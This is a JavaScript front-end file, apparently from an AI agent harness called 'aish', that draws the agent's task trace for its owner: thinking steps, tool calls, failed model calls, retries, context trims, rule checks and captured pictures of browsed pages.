  // Outside content aish delivered as a note — never his words, never aish's.
  monitor_snapshot: ["inform", "Gave it the previous run's snapshot (outside content)"],
  inbox_report: ["inform", "Gave it the inbox report (outside content)"],
};
const HARNESS_COLORS = { enforce: "var(--orange)", guide: "var(--yellow)", inform: "var(--dim)" };

// The note's first line without its bracket framing ("[aish: …]", "[I moved
// …]"), for the row's sub-line. The full text, framing included, is the tap.
function harnessHeadline(text) {
  let body = String(text || "").trim();
  if (body.startsWith("<system-reminder>")) {
    // A wrapped note, or claude-max's rules prose: the frame, then the note.
    body = body.slice(17).replace(/<\/system-reminder>$/, "").trim();
  }
  if (body.startsWith("[aish: ")) body = body.slice(7);
  else if (body.startsWith("[")) body = body.slice(1);
  const first = body.split("\n")[0].replace(/<\/system-reminder>$/, "");
  return first.endsWith("]") ? first.slice(0, -1) : first;
}

// What a decision made beside the acting model produced (contract §3.18), as
// [icon, colour, title, sub-line]. Results only, in what HE can see: which
// rules govern the turn, how the answer's checks ended, what became of his
// words when a rule was written from them. An `of` this does not know still
// draws, as what it is.
function outcomeView(step) {
  const names = (xs) => (xs || []).join(", ");
  if (step.of === "rules") {
    const bound = (step.bound || []).map((b) => b.rule);
    const extra = [];
    if ((step.unevaluable || []).length) extra.push(`could not evaluate: ${names(step.unevaluable)}`);
    if ((step.broken || []).length) extra.push(`does not compile: ${names(step.broken)}`);
    return ["enforce", bound.length ? "var(--orange)" : "var(--dim)",
      bound.length ? `Rules in force: ${names(bound)}` : "No rule in force for this turn",
      [`${bound.length} of ${step.checked || 0} rules apply`, ...extra].join(" · ")];
  }
  if (step.of === "answer_check") {
    const missed = step.not_followed || [];
    return missed.length
      ? ["denied", "var(--orange)", `Answer delivered without following: ${names(missed)}`,
         (step.met || []).length ? `met: ${names(step.met)}` : ""]
      : ["check", "var(--green)", `Answer met ${(step.met || []).length} rule check${(step.met || []).length === 1 ? "" : "s"}`,
         names(step.met)];
  }
  if (step.of === "rule_compile") {
    const how = [step.rounds ? `${step.rounds} round${step.rounds === 1 ? "" : "s"}` : "", step.model || ""]
      .filter(Boolean).join(" · ");
    if (step.status === "compiled") return ["write", "var(--green)", "Turned your words into a rule", how];
    if (step.status === "partial") {
      return ["write", "var(--orange)", "Turned part of your words into a rule", `not enforced: ${step.dropped || "?"}`];
    }
    if (step.status === "unreachable") {
      return ["denied", "var(--red)", "Could not reach a model to write the rule", step.error || how];
    }
    return ["denied", "var(--orange)", "Could not turn your words into a rule", how];
  }
  if (step.of === "objective") {
    // aish's reading of why he is here, rewritten after this turn — in the
    // model's words, never his (docs/objective.md).
    if (step.status === "revised") {
      return ["inform", "var(--blue)",
        step.change === "pivoted" ? "Rewrote the objective — you turned to something else" : "Rewrote the objective",
        step.statement || ""];
    }
    return ["denied", "var(--orange)", "Could not update the objective", step.why || step.model || ""];
  }
  return ["dot", "var(--dim)", `aish decided: ${step.of || "?"}`, ""];
}

// The result of a decision made beside the acting model (§3.18). One that
// belongs to a call (a rule compiled from his words) draws under it.
function drawOutcome(t, step) {
  t.started += 1;
  const [icon, color, title, sub] = outcomeView(step);
  const owner = step.call
    ? [...t.inner.querySelectorAll(".step")].find((r) => r.dataset && r.dataset.call === String(step.call))
    : null;
  traceRow(t, traceSvg(icon, color), title, sub,
    owner ? stepUnder(owner._ref || (owner._ref = { row: owner })) : undefined)
    .row.classList.add("step-outcome");
  updateTraceHead(t);
}

// The owner's act on an inbox item (contract §3.25). Since 2026-11-12 his
// resolve / restore applies with no card, so what was marked done reaches him
// as this row, composed here from the act's own record — code's words and the
// counterparty's address, never a subject and never the model's account of it.
// Every outcome draws, saying what the record holds; an unknown verb or
// outcome still draws, as what it is. Live and cold take this one function.
const ITEM_ACT_DONE = {
  resolve: "Marked done", restore: "Kept open",
  vouch: "Allowed a sender to settle items", revoke: "Stopped a sender settling items",
};
const ITEM_ACT_NOT = {
  blocked: "the task was not a message you sent",
  denied: "you declined the card",
  held: "held on the card — nothing changed",
  not_applied: "refused when saving — nothing changed",
};
function itemActView(step) {
  const verb = ITEM_ACT_DONE[step.verb] || `Inbox item: ${step.verb || "?"}`;
  const what = step.what ? step.what.charAt(0).toUpperCase() + step.what.slice(1) : "";
  const item = [what, step.party || ""].filter(Boolean).join(" — ")
    + (step.day ? ` (${step.day})` : "");
  if (step.outcome !== "applied") {
    const why = ITEM_ACT_NOT[step.outcome] || `not saved (${step.outcome || "?"})`;
    return ["denied", "var(--orange)", `Not changed: ${verb.toLowerCase()}`,
      [item, why].filter(Boolean).join(" · ")];
  }
  const how = step.carded ? "approved on a card" : "no card — you asked for it";
  const undo = step.carded === false && step.verb === "resolve" ? "say “restore” to bring it back" : "";
  return ["check", "var(--green)", verb, [item, how, undo].filter(Boolean).join(" · ")];
}

function drawItemAct(t, step) {
  t.started += 1;
  const [icon, color, title, sub] = itemActView(step);
  const owner = step.call
    ? [...t.inner.querySelectorAll(".step")].find((r) => r.dataset && r.dataset.call === String(step.call))
    : null;
  const ref = traceRow(t, traceSvg(icon, color), title, sub,
    owner ? stepUnder(owner._ref || (owner._ref = { row: owner })) : undefined);
  ref.row.classList.add("step-item-act");
  // A tap opens the call it belongs to: the act is that call's result.
  if (step.call) ref.row.dataset.call = String(step.call);
  updateTraceHead(t);
}

// A result decided AFTER the answer, off the turn — the objective tracker's
// (§3.18). Live, the turn's card is finished by then, and a step through
// traceStep would open an empty card of its own; so it joins the card it
// belongs to, the last one finished, and that card's cached record is dropped
// so a tap on the new row finds its step. On cold replay the record sits inside
// its turn, whose card is still open, and draws through traceStep like any row.
// With no card at all there is nothing to attach to, and it draws nowhere —
// the objective strip says the same thing.
let lastFinishedTrace = null;
function afterTurnStep(step) {
  if (replaying && currentTrace) { traceStep(step); return; }
  const t = lastFinishedTrace;
  if (!t || step.kind !== "outcome") return;
  drawOutcome(t, step);
  t.dossier = null;
}

function traceStep(step) {
  const t = ensureTrace();
  if (step.kind === "thinking_start") {
    // A new model turn: the previous turn's words no longer describe it.
    t.turnSay = t.turnGist = t.liveGist = null;
    t.answering = false;
    // A live, highlighted "Thinking…" row — the active step on the timeline.
    if (!t.thinkingRow) {
      t.started += 1;
      const ref = traceRow(t, '<span class="spin spin-purple"></span>', "Thinking…", "");
      ref.row.classList.add("running", "active-step");
      startStepTimer(t, ref);
      t.thinkingRow = ref;
    }
    updateTraceHead(t);
    return;
  }
  if (step.kind === "thinking_cancel") {
    // A plain answer needs no thinking row — but if the answer already streamed
    // into it (relabeled "Answering…"), keep it as a finalized "Answered" step
    // instead of dropping it.
    // A text-only turn never emits a "thinking" step (that only fires when the
    // turn has tool calls), so this is the only place its token usage AND its
    // duration land. Unbooked, the finished header contradicted its own
    // timeline: a turn that thought for 3.6s, ran one tool for 2.2s and then
    // spent 23s writing the answer summarized itself as "Worked for 5.8s" with
    // an "Answered in 23s" row sitting right below it. Writing the answer is
    // the work the turn is usually mostly made of.
    accountStepTime(t, step.secs);
    if (step.tokens) { t.tokensIn += step.tokens[0] || 0; t.tokensOut += step.tokens[1] || 0; }
    if (step.ctx) setCtxFill(step.ctx);
    if (t.thinkingRow) {
      // `answered` is the record's own word that this call wrote the answer
      // (#403). A cold replay lifts the answer out to `done`, so no token ever
      // reaches this row and `isAnswer` alone dropped the answer step on every
      // reopened chat; the step carries it so hot and cold take one branch.
      // `isAnswer` stays for a live stream from a server older than the stamp.
      if (t.thinkingRow.isAnswer || step.answered) finalizeAnswerRow(t, t.thinkingRow, step.secs);
      else { retireThinkingRow(t, t.thinkingRow); t.started -= 1; }
      t.thinkingRow = null;
    }
    updateTraceHead(t);
    return;
  }
  if (step.kind === "thinking") {
    accountStepTime(t, step.secs);
    if (step.tokens) { t.tokensIn += step.tokens[0] || 0; t.tokensOut += step.tokens[1] || 0; }
    if (step.ctx) setCtxFill(step.ctx);
    // The model's own words for this turn (say = preamble, gist = thinking
    // text) — the header prefers these over the deterministic tool line.
    t.turnSay = step.say || null;
    t.turnGist = step.gist || null;
    t.liveGist = null; // the persisted gist supersedes the streamed one
    // A "thinking" step only fires when the turn ended in tool calls, so any
    // streamed text was preamble narration — not the answer.
    t.answering = false;
    if (t.thinkingRow) { // finalize the live row in place
      const ref = t.thinkingRow;
      clearStepTimer(t, ref);
      ref.row.classList.remove("running", "active-step");
      ref.row.classList.add("step-think"); // a model call, for the inspector (#352)
      ref.badge.innerHTML = traceSvg("thinking", "var(--purple)");
      ref.titleEl.textContent = `Thought for ${fmtSecs(step.secs)}`;
      // History bonus: the row keeps the thinking gist as its subtitle —
      // must match the replay branch below or hot/cold rows diverge.
      if (step.gist && !ref.main.querySelector(".step-sub")) {
        const subEl = document.createElement("span");
        subEl.className = "step-sub";
        subEl.textContent = step.gist;
        ref.main.appendChild(subEl);
      }
      t.thinkingRow = null;
    } else {
      t.started += 1;
      const ref = traceRow(t, traceSvg("thinking", "var(--purple)"),
        `Thought for ${fmtSecs(step.secs)}`, step.gist || "");
      ref.row.classList.add("step-think");
    }
    updateTraceHead(t);
    return;
  }
  if (step.kind === "trim") {
    // The one governance record that draws a row (#243). Every other one
    // describes a decision you can look up; this one CONTRADICTS what is in
    // front of you — the transcript above still shows the whole page while the
    // model was handed 200 characters of it, and the transcript is what you are
    // reading. It marks the turn it prepared; which results, and whether they
    // can be paged back, are in the full record one tap below.
    t.started += 1;
    const n = step.affected || 0;
    const recoverable = (step.stubbed || []).filter((x) => x.continuation).length;
    const tail = recoverable === n && n
      ? "the model can read them back on demand"
      : recoverable
        ? `${recoverable} of them can be read back on demand`
        : "the model cannot get them back";
    // The local window's second lever cuts earlier MESSAGES, not results, and
    // its over-budget record cut nothing at all (#415) — each says what it did.
    const turns = ["turns_oldest_first", "mid_task_turns"].includes(step.policy);
    // The argument lever (#429) shortens what earlier CALLS were given, and a
    // pass planned and not made (`could_free`) shortened nothing at all.
    const args = ["args_oldest_first", "mid_task_args"].includes(step.policy);
    const what = turns ? "message" : args ? "tool call" : "result";
    const ref = step.policy === "over_budget"
      ? traceRow(
        t, traceSvg("thinking", "var(--dim)"),
        "Sent a request larger than the local window allows",
        `estimated ${step.estimate_after} tokens, budget ${step.budget}; nothing left to shorten`
      )
      : step.could_free !== undefined
        ? traceRow(
          t, traceSvg("thinking", "var(--dim)"),
          "Left the earlier conversation as it was",
          // Measured against the anchored estimate (#439), so it can be negative.
          step.could_free > 0
            ? `shortening it would free only ${step.could_free} tokens (under ${step.min_yield})`
            : step.could_free < 0
              ? `shortening it would free nothing: the estimate would rise by ${-step.could_free} tokens`
              : "shortening it would free nothing"
        )
        : traceRow(
          t, traceSvg("thinking", "var(--dim)"),
          `Shortened ${n} earlier ${what}${n === 1 ? "" : "s"}${args ? (n === 1 ? "'s arguments" : "' arguments") : ""} for the model`,
          tail
        );
    // Which trim: a mid-task one is a step of the record, a seed one is part
    // of what the first model call started from ([TRACE-CLOSE]'s inspector).
    ref.row.classList.add("step-trim");
    ref.row.dataset.policy = String(step.policy || "");
    return;
  }
  if (step.kind === "knowledge") {
    t.started += 1;
    const items = step.items || [];
    const nSkill = items.filter((i) => i.kind === "skill" && i.slot !== "third_party").length;
    const nThird = items.filter((i) => i.kind === "skill" && i.slot === "third_party").length;
    const nMem = items.length - nSkill - nThird;
    const parts = [];
    if (nSkill) parts.push(`${nSkill} skill${nSkill === 1 ? "" : "s"}`);
    if (nThird) parts.push(`${nThird} third-party`);
    if (nMem) parts.push(`${nMem} ${nMem === 1 ? "memory" : "memories"}`);
    // The name rail (slice 2): files named in his message — counted by name,
    // since one file can be both preloaded and pointed at.
    const rail = step.entities || {};
    const named = new Set([...(rail.preloaded || []), ...(rail.pointers || [])]
      .map((f) => f.label).concat((rail.ambiguous || []).flatMap((a) => a.labels || [])));
    if (named.size) parts.push(`${named.size} named file${named.size === 1 ? "" : "s"}`);
    const { main, row } = traceRow(
      t, traceSvg("knowledge", "var(--yellow)"), "Recalled knowledge",
      `${parts.join(" · ") || items.length} from past work`
    );
    // A step of the record (#386): the dossier's `knowledge` step, counted per
    // kind in card order like the other between-round rows (inspectKeys).
    row.classList.add("step-knowledge");
    if (items.length) {
      const chips = document.createElement("div");
      chips.className = "know-chips";
      for (const it of items) {
        const isThird = it.kind === "skill" && it.slot === "third_party";
        const isSkill = it.kind === "skill" && !isThird;
        const chip = document.createElement("span");
        chip.className = "know-chip " + (isThird ? "third-party" : isSkill ? "skill" : "mem");
        const tag = document.createElement("span");
        tag.className = "know-tag";
        tag.textContent = isThird ? "3P" : isSkill ? "SKILL" : "MEM";
        chip.append(tag, document.createTextNode(it.label || ""));
        chips.appendChild(chip);
      }
      main.appendChild(chips);
    }
    updateTraceHead(t);
    return;
  }
  if (step.kind === "injected") {
    // A message the user typed mid-task (issue #95): injected as steering into
    // the running task, not deferred as a separate follow-up. Render a distinct
    // note in the trace and retire its queued chip (a no-op on cold replay,
    // where no chip exists). Emitted identically live and by reconstruct_events.
    t.started += 1;
    traceRow(t, traceSvg("chat", "var(--blue)"), "You added", step.text || "")
      .row.classList.add("step-steer");
    // His words also go where his words go. The row alone lived inside a card
    // that collapses when the turn ends, so the message he typed left the queue
    // strip and was then visible nowhere — it read as never sent. Drawn here,
    // the one handler live and replay share, so both place it alike (L2).
    if (step.text) addMsg("user steer", step.text);
    removeQueueChip(step.text);
    updateTraceHead(t);
    return;
  }
  if (step.kind === "harness") {
    // Something aish itself said to the model (contract §3.17) — a check that
    // held the answer, a stop, a nudge, a note about a /cd. It reaches the
    // model in the conversation like a message, which is why the model can
    // mistake it for you; here it is drawn as what it is. A tap opens its step
    // (`h<n>`), which shows the exact text. Built live and on replay from the
    // same note record (L2).
    t.started += 1;
    const [icon, title] = HARNESS_SOURCES[step.source] || ["inform", "aish told the model"];
    // Words aish put INSIDE a tool result belong to that call: drawn under its
    // row, which both paths have already drawn (the result follows its step).
    const owner = step.call
      ? [...t.inner.querySelectorAll(".step")].find((r) => r.dataset && r.dataset.call === String(step.call))
      : null;
    traceRow(t, traceSvg(icon, HARNESS_COLORS[icon]), title, harnessHeadline(step.text),
      owner ? stepUnder(owner._ref || (owner._ref = { row: owner })) : undefined)
      .row.classList.add("step-harness", `step-harness-${icon}`);
    updateTraceHead(t);
    return;
  }
  if (step.kind === "outcome") { drawOutcome(t, step); return; }
  if (step.kind === "item_act") { drawItemAct(t, step); return; }
  if (step.kind === "model_error") {
    // A failed model call draws a row for the same reason `trim` does: it
    // CONTRADICTS what is in front of you. Before #261 this was a grey echo
    // bubble — live transport only, never written to the session log — so a
    // retried-then-recovered call left the trace showing an unexplained gap,
    // and a cold reload erased even the bubble. Absence as evidence, which is
    // the one thing docs/trace-contract.md §0 exists to prevent.
    //
    // It draws UNDER the model call it failed (#374): a retry is the same
    // call still being made, so the row belongs to the live "Thinking…" step
    // — beside it, the highlighted box covered the rail and the failure read
    // as a detached event under a broken line. With no call open (the final
    // give-up after the row closed, a log that never wrote thinking_start)
    // it stays on the timeline itself; retireThinkingRow keeps it there when
    // the call's row is later dropped. Same code on both paths: replay walks
    // thinking_start in file order too, so hot and cold nest alike (L2).
    t.started += 1;
    const what = String(step.class || "error").replace(/_/g, " ");
    const status = step.status ? ` (${step.status})` : "";
    let tail;
    if (step.action === "switch_model") {
      // You had picked another model; the row that follows says which.
      tail = `attempt ${step.attempt} — not retried: switching to the model you picked`;
    } else if (step.action === "retry") {
      const secs = Math.round(step.waited_s || 0);
      // A second lost connection on local: sends a SMALLER request (#419);
      // the trim row that follows says what was cut.
      const how = step.lost_connection >= 2
        ? `connection lost on ${step.lost_connection} sends — shortening the conversation, retrying`
        : "retrying";
      tail = secs ? `attempt ${step.attempt} — ${how} in ${secs}s`
                  : `attempt ${step.attempt} — ${how}`;
    } else if (step.bound === "lost_connection") {
      // Ended by the count of lost connections, not by time or attempts: a
      // request that may be what brings the server down is not sent again.
      tail = `connection lost on ${step.lost_connection} sends of this call — not sent again`;
    } else if (step.scope === "long") {
      // The distinction the whole record exists for: a spent quota is not a
      // busy one, and telling the two apart is what stops a pointless Retry.
      tail = "this quota is spent, not busy — retrying will not help";
    } else if (step.retryable === false) {
      tail = "retrying cannot change this";
    } else if (step.bound === "wait_budget") {
      // WHICH bound ended it (#337). The retry is bounded by a wait budget, so
      // "5 of 8 attempts" reads as a count that stopped early for no stated
      // reason — the count was never the thing that bound.
      const waited = Math.round(step.waited_total_s || 0);
      tail = `waited ${waited}s, as long as this turn may — gave up after ${step.attempt} attempts`;
    } else {
      tail = `gave up after ${step.attempt} of ${step.attempts} attempts`;
    }
    if (step.timed_out) {
      // aish's own clock expired (#419) — not a connection anyone saw drop.
      const limit = typeof step.read_timeout_s === "number" ? ` of ${step.read_timeout_s} s` : "";
      tail = `aish's read timeout${limit} expired · ${tail}`;
    }
    const into = t.thinkingRow ? stepUnder(t.thinkingRow) : null;
    traceRow(t, traceSvg("denied", "var(--red)"), `Model call failed — ${what}${status}`, tail, into)
      .row.classList.add("step-model-error");
    updateTraceHead(t);
    return;
  }
  if (step.kind === "model_switch") {
    // You picked another model while the turn ran. A step that was running
    // finished on the old one; the row says which opening the switch took, as
    // the record states it. Under the open call when it replaced a wait or a
    // retry of that call — the same placement a failed call's row has.
    t.started += 1;
    const taken = {
      step_boundary: "after the running step finished",
      retry_wait: "instead of waiting to retry",
      headroom_wait: "instead of waiting for rate-limit headroom",
      after_failure: "the call had failed — the new model was asked instead",
    }[step.during]
      // A value this page does not know is shown as written, never explained.
      || (step.during ? String(step.during).replace(/_/g, " ") : "aish did not record when");
    const into = t.thinkingRow ? stepUnder(t.thinkingRow) : null;
    traceRow(t, traceSvg("chat", "var(--blue)"), `You switched the model — ${step.to_model}`,
      `from ${step.from_model} · ${taken}`, into).row.classList.add("step-model-switch");
    updateTraceHead(t);
    return;
  }
  if (step.kind === "retry") {
    // You pressed Retry (#339). The four presses that produced that issue left
    // the log with nothing to say they had happened — and the attempt each one
    // discarded was DELETED, so an investigation reasoning from the gap called
    // it a stall. Both halves are on screen now: the press is a step on the
    // turn it opened, and it says the records are still there.
    t.started += 1;
    const prev = step.previous || {};
    const ended = prev.ended === "failed"
      // Named only where the log named it: a call that gave up says which
      // failure it was, one that never wrote a reason must not be given one.
      ? (prev.failure
          ? `the attempt before it failed — ${String(prev.failure).replace(/_/g, " ")}`
          : "the attempt before it failed")
      : prev.ended === "ok"
        ? "the attempt before it had finished"
        : "aish did not record how the attempt before it ended";
    // Which of Retry's two acts the press performed (#387) — the record says
    // it, the row does not work it out. A continuation keeps what the attempt
    // had already done; a regenerate discards it (kept on disk, superseded),
    // and one the continuation bound forced says so. A record from before
    // #387 carries no `continued` and was always a regenerate.
    const act = step.continued
      ? "continuing from what it had already done"
      : step.bound === "attempts"
        ? "continued as many times as allowed — starting over; its records are kept, superseded"
        : "its records are kept, superseded";
    traceRow(
      // The same icon "You added" uses: both rows are the owner reaching into
      // a turn, and they should read as the same kind of thing.
      t, traceSvg("chat", "var(--blue)"),
      step.by === "owner" ? `You retried — attempt ${step.attempt}` : `Retried — attempt ${step.attempt}`,
      `${ended} · ${act}`
    ).row.classList.add("step-retry");
    updateTraceHead(t);
    return;
  }
  if (step.kind === "tool_start") { toolStart(t, step); return; }
  if (step.kind === "tool") { toolFinish(t, step); return; }
}

// A "SKILL" pill on read_skill rows, mirroring the knowledge-preload chips so
// recalling a specific skill reads consistently with them (vs. memory).
function knowledgeTag(ref, name) {
  if (name !== "read_skill") return;
  const tag = document.createElement("span");
  tag.className = "step-tag know";
  tag.textContent = "SKILL";
  ref.titleEl.appendChild(tag);
}

// [TRACE-FRAME-START]
// Why a browse step has no picture. Four, closed, matching browse.py's
// NO_FRAME_* — a page that never had one and a page whose capture failed are
// different facts, and a row that showed neither would read as neither.
//
// `password` says what was SEEN, never what the page WAS: the check behind it
// is a password box, and an email-first login's first step does not have one.
// The first two are READ-ONLY since #320: nothing emits them any more, and they
// stay here because they are in logs already on disk. A reader that cannot
// render a word an older writer emitted turns a recorded fact into a blank.
const FRAME_ABSENT = {
  password: "no picture — this page was showing a password box",
  unknown: "no picture — the page would not say whether it asks for a password",
  hands: "no picture — you were driving the browser yourself",
  failed: "no picture — the capture did not come back",
};

// What the page LOOKED LIKE when the model read it (#289): the one thing about
// a browsed page nobody could check, because aish drives pages the owner never
// sees. A node for the step's row, or null when the step is about anything else.
//
// The claim is deliberately narrow and is exactly what the capture enforces:
// the picture is of the page at the moment the model was shown it. It is NOT
// "what the model saw" — the model is handed text and a control list, and a
// page can repaint after the shutter.
//
// `frameSrc` and nothing else builds the URL. It used to be `imageSrc`, on the
// reasoning that a frame is a picture in the transcript like any other — and
// #318 is the finding that it is not: a frame is a picture of a page from
// OUTSIDE, and it moved to a store of its own that `/file` does not serve.
function framePicture(path, name) {
  if (!path) return null;
  const src = frameSrc(path);
  if (!src) return null;
  const wrap = document.createElement("div");
  wrap.className = "step-frame";
  const img = document.createElement("img");
  img.loading = "lazy";
  img.alt = name;
  // The bytes are a bounded LRU cache and are purgeable on their own
  // schedule, so a record can outlive what it points at. Never let that read
  // as though nothing was ever captured — but say only what a failed load
  // actually proves: from here an evicted file, a stale token and a server
  // that is not answering are the same event. `aish explain` stats the path
  // and so is the surface that gets to use the word purged.
  img.onerror = () => {
    wrap.textContent =
      "the picture of this page could not be loaded (the store may have cleared it)";
    wrap.className = "step-sub step-frame-gone";
  };
  img.onclick = () => openPreview(src, name, [{ src, name, file: path }], 0);
  img.src = src;
  wrap.appendChild(img);
  return wrap;
}

// What the picture is EVIDENCE OF, under the picture. A frame on its own
// answers "what did this page look like"; the question actually asked of a
// browse step is "what did this press do", and he was left reconstructing the
// second from the first — which is the thing live watching is bad at and a
// reviewable record is meant to fix.
//
// Both facts are carried on the step, never derived here: the writer is the
// only side that held the page before AND the page after, and a renderer
// guessing at a navigation would be a second answer to a question that already
// has one. A step with no recorded address grows no caption at all — a frame
// from a log written before this is still a frame, and "unknown" would be this
// renderer claiming the writer tried.
function frameWhere(step) {
  if (!step.frame_url) return null;
  const cap = document.createElement("div");
  cap.className = "step-sub step-frame-where";
  // Worded to exactly what the writer knows. `frame_from` is the page this
  // chat was LAST SHOWN — which is what the delta is a delta of — so "aish was
  // on X before this" is enforced, while "navigated here from X" would claim
  // no other document sat between the two, which nothing checks.
  cap.textContent = step.frame_from
    ? `${step.frame_url} — aish was on ${step.frame_from} before this`
    : `${step.frame_url} — the address did not change`;
  return cap;
}

// Should this step's recorded console be DRAWN? Recorded always, surfaced on
// anomaly — and "anomaly" means aish's OWN observation that the step did not
// do what it looked like it should, each one a fact the step itself carries:
// the tool failed (`ok: false`), aish said it could not carry the action out
// (`problem`), the action's delta against the page last shown came back empty
// (`unchanged` — the one case where an empty report and a thrown handler are
// one answer), or a click could not land and was never got through
// (`covered` without `dismissed`). Never the page's own noisiness: the number
// of sites that log errors on every healthy page is enormous, and a step
// painted with them reads as a failure nothing observed — the owner's first
// successful automatic sign-in rendered covered in console blocks. A clean
// step draws nothing; the lines stay on the record and `aish explain` reads
// them back unconditionally, because a dossier is opened on purpose.
function consoleWanted(step) {
  return step.ok === false
    || !!step.problem
    || !!step.unchanged
    || !!(step.covered && step.covered.by && !step.covered.dismissed);
}

// aish's own sentence that this action could not be carried out as asked —
// the step's `problem`, verbatim. It is what explains why a console follows on
// a row whose tool-level status still reads ok (a browse whose action failed
// still returns a page). Set as text: it quotes page-authored names inside it.
// Skipped when a covered block is drawn — COVERED_STUCK and the cover are the
// same fact worded twice, and the cover's wording is the owner's.
function problemBlock(problem) {
  const box = document.createElement("div");
  box.className = "step-sub step-problem";
  box.textContent = String(problem);
  return box;
}

// The action's delta against the page last shown came back empty. A fact and
// not a failure — a press that legitimately changes nothing also records it —
// worded to exactly what the writer computed.
function unchangedBlock() {
  const box = document.createElement("div");
  box.className = "step-sub step-unchanged";
  box.textContent = "nothing on the page changed when aish did this";
  return box;
}

// The page's own console during this action (errors, warnings and uncaught
// exceptions). The heading is not decoration: these are the PAGE's words, and
// a block of monospace under an aish row would otherwise read as aish
// reporting on itself. It is drawn as text and never as markup — the residual
// attack is a page writing something that looks like part of the app.
function consoleBlock(lines, whose) {
  const box = document.createElement("div");
  box.className = "step-console";
  const head = document.createElement("div");
  head.className = "step-console-head";
  head.textContent = `${whose} wrote this to its own console — the page's words, not aish's`;
  box.appendChild(head);
  for (const line of lines) {
    const row = document.createElement("div");
    row.className = "step-console-line mono";
    row.textContent = String(line);
    box.appendChild(row);
  }
  return box;
}

// What was found SITTING ON TOP of the control this step pressed (#321).
//
// Not a console block and deliberately not drawn as one: a press that never
// landed writes nothing to a console, because no handler ran — this is aish's
// own observation about its own hands, and it is the line that explains the
// silence rather than another entry in it. The element's name is the PAGE's
// word for itself, so it is quoted, and it is set as text and never as markup.
//
// Worded to the CLICK and no wider. Nothing here knows whether a rung below
// the click then got the press through; the row's own status and notice say
// that, and a caption implying the action failed would be a claim this field
// cannot make.
function coveredBlock(covered) {
  if (!covered || !covered.by) return null;
  const box = document.createElement("div");
  box.className = "step-sub step-covered";
  const said = `a click could not land — the page had "${covered.by}" on top of the control`;
  box.textContent = covered.dismissed
    ? `${said} — aish dismissed it and clicked again`
    : said;
  return box;
}

// The sign-in aish made INSIDE this call, on a page of its own (#320). It is
// captured today and was rendered nowhere, so the owner went looking for it,
// could not find it, and went on reading a failed sign-in through somebody
// else.
//
// It is deliberately NOT hung on the step's `frame` key. That key claims "the
// page at the moment the model was SHOWN it", and the model is never shown the
// sign-in page — it is a different document the model did not ask for and
// cannot name. Borrowing the key would be a stated guarantee wider than the
// capture enforces, so this has its own, and says out loud which page it is.
//
// It says ATTEMPTED, and more only where the record does: `host` is written
// whenever a sign-in was TRIED, success or failure, and `ok` — written since
// the outcome joined the record — is `SignInResult.ok`, set only where the
// walled URL was read afresh and the session was seen to come up. A block
// without `ok` is an older log, and gets the attempt sentence alone; the
// renderer may not say more than the record does.
//
// The console follows the same surface-on-anomaly rule the step's own console
// does: a renewal that WORKED is the ordinary ending, and the owner's first
// successful one rendered covered in the login page's everyday errors. Not
// seen to come up (or unknown) still shows it — that is the failure the
// record was built for, and the eon.pl day it exists to end.
function signinEvidence(signin) {
  if (!signin || !signin.host) return null;
  const box = document.createElement("div");
  box.className = "step-signin";
  const head = document.createElement("div");
  head.className = "step-sub step-signin-head";
  const outcome = signin.ok === true ? " and the session came up"
    : signin.ok === false ? " and the session was not seen to come up" : "";
  head.textContent = `aish attempted an automatic sign-in at ${signin.host} during this step${outcome} — below is that page, not the one above`;
  box.appendChild(head);
  const shot = framePicture(signin.frame, `the sign-in page at ${signin.host}`);
  if (shot) {
    box.appendChild(shot);
  } else if (FRAME_ABSENT[signin.frame_skipped]) {
    const note = document.createElement("div");
    note.className = "step-sub step-frame-none";
    note.textContent = FRAME_ABSENT[signin.frame_skipped];
    box.appendChild(note);
  }
  const covered = coveredBlock(signin.covered ? { by: signin.covered } : null);
  if (covered) box.appendChild(covered);
  if (signin.console && signin.console.length && signin.ok !== true) {
    box.appendChild(consoleBlock(signin.console, "the sign-in page"));
  }
  return box;
}

function traceFrame(step) {
  const parts = [];
  const picture = framePicture(step.frame, "the page as aish read it");
  if (picture) {
    const where = frameWhere(step);
    if (where) picture.appendChild(where);
    parts.push(picture);
  } else if (!step.frame && FRAME_ABSENT[step.frame_skipped]) {
    const note = document.createElement("span");
    note.className = "step-sub step-frame-none";
    note.textContent = FRAME_ABSENT[step.frame_skipped];
    parts.push(note);
  }
  const cover = coveredBlock(step.covered);
  if (cover) parts.push(cover);
  if (step.problem && !cover) parts.push(problemBlock(step.problem));
  if (step.unchanged) parts.push(unchangedBlock());
  // Surfaced only on a step that recorded its own anomaly (consoleWanted);
  // the record itself is unconditional and `aish explain` reads all of it.
  if (step.console && step.console.length && consoleWanted(step)) {
    parts.push(consoleBlock(step.console, "the page"));
  }
  const signin = signinEvidence(step.signin);
  if (signin) parts.push(signin);
  // Nothing recorded, nothing drawn. A step that carries none of this — every
  // tool that never had a page, and every log written before any of it existed
  // — must not grow a row implying a capture was even considered.
  if (!parts.length) return null;
  if (parts.length === 1) return parts[0];
  const wrap = document.createElement("div");
  wrap.className = "step-evidence";
  for (const part of parts) wrap.appendChild(part);
  return wrap;
}
// [TRACE-FRAME-END]

// The ids a tool row is joined to the record by (#352): its `call`, and the
// model call that issued it where the step carries one (omitted on a backend
// that records none, and on a log older than the stamp). Written on both the
// start and the finish so a row synthesized on replay carries them too.
function stampCallRow(ref, step) {
  if (step.call) ref.row.dataset.call = String(step.call);
  if (step.model_call) ref.row.dataset.modelCall = String(step.model_call);
}

function toolStart(t, step) {
  t.started += 1;
  const [title, iconKey] = TOOL_META[step.name] || [step.name, "dot", "--dim"];
  const ref = traceRow(t, SPINNER, title, step.name === "run_command" ? "" : step.summary);
  knowledgeTag(ref, step.name);
  stampCallRow(ref, step);
  ref.row.classList.add("running", "active-step");
  startStepTimer(t, ref);
  t.running.push({ name: step.name, summary: step.summary || "", command: step.command || "" });
  // The command + output + exit for run_command are drawn by the terminal
  // block that command_start builds once the command is approved and runs;
  // while the approval card is up the row is just the spinner.
  t.pending = { ...ref, name: step.name };
  updateTraceHead(t);
}

const STEP_FLASH_MS = 1400;

// The join between an action that was HELD and the one the model proposed next
// (#323). Approve-with-comment never runs what was on the card: it holds it and
// tells the model to re-propose, so without this the timeline read as two
// unrelated proposals with a dead row between them.
//
// The wording is the load-bearing part. `replaces` asserts exactly one thing —
// the first later call to the SAME tool while a hold was outstanding — so the
// row may say the ordering and nothing else. "Reworked from", "corrected
// version of" or "in response to your comment" would each state something no
// line of code checked; the held step's own command is what settles whether
// this one differs, which is why the sentence is a way BACK to it rather than a
// verdict about it. Neutral, never red: nothing here observed a problem.
function heldJoin(t, step) {
  if (!step.replaces) return null;
  const label = "Proposed after the held step";
